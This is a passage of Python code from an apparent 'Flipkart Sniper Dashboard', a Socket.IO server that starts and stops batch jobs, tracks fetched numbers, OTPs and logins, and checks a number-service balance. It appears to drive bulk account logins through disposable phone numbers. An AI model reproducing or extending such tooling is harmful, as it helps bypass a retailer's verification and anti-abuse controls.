    state.stats   = {"fetched": 0, "numbers": 0, "otp": 0, "login": 0}
    state.orders  = {}
    await emit_stats()
    await sio.emit("orders_clear", {})

    await emit_log(
        f"▶ Starting {provider.upper()} sniper — {tabs} tab(s), {speed} speed", "info"
    )
    await sio.emit("started", {})

    if provider == "meow":
        asyncio.create_task(run_meow_batch(tabs, speed))
    else:
        asyncio.create_task(run_firebase_batch(tabs, speed))

@sio.on("stop")
async def on_stop(sid):
    if state.stop_event:
        state.stop_event.set()
    state.running = False
    await emit_log("⏹ Stopped.", "warn")
    await sio.emit("stopped", {})

@sio.on("update_config")
async def on_update_config(sid, data):
    global config
    config.update(data)
    save_config(config)
    await sio.emit("config", config, to=sid)
    await emit_log("Settings saved ✓", "success")

@sio.on("get_balance")
async def on_get_balance(sid):
    async with aiohttp.ClientSession() as session:
        bal = await meow_balance(session)
    await sio.emit("balance", {"meow": bal}, to=sid)

@sio.on("clear_used")
async def on_clear_used(sid):
    state.used = set()
    if os.path.exists(USED_FILE):
        os.remove(USED_FILE)
    await sio.emit("stats_update", {**state.stats, "used_count": 0}, to=sid)
    await emit_log("used.txt cleared.", "warn")

# ── Startup ───────────────────────────────────────────────────────────────────
@app.on_event("startup")
async def on_startup():
    asyncio.create_task(resource_monitor())

# ── Entry point ───────────────────────────────────────────────────────────────
if __name__ == "__main__":
    port = int(os.environ.get("PORT", 8000))
    print(f"\n⚡  Flipkart Sniper Dashboard  —  http://localhost:{port}\n")
    init_failed_csv()
    uvicorn.run(sio_app, host="0.0.0.0", port=port, log_level="warning")
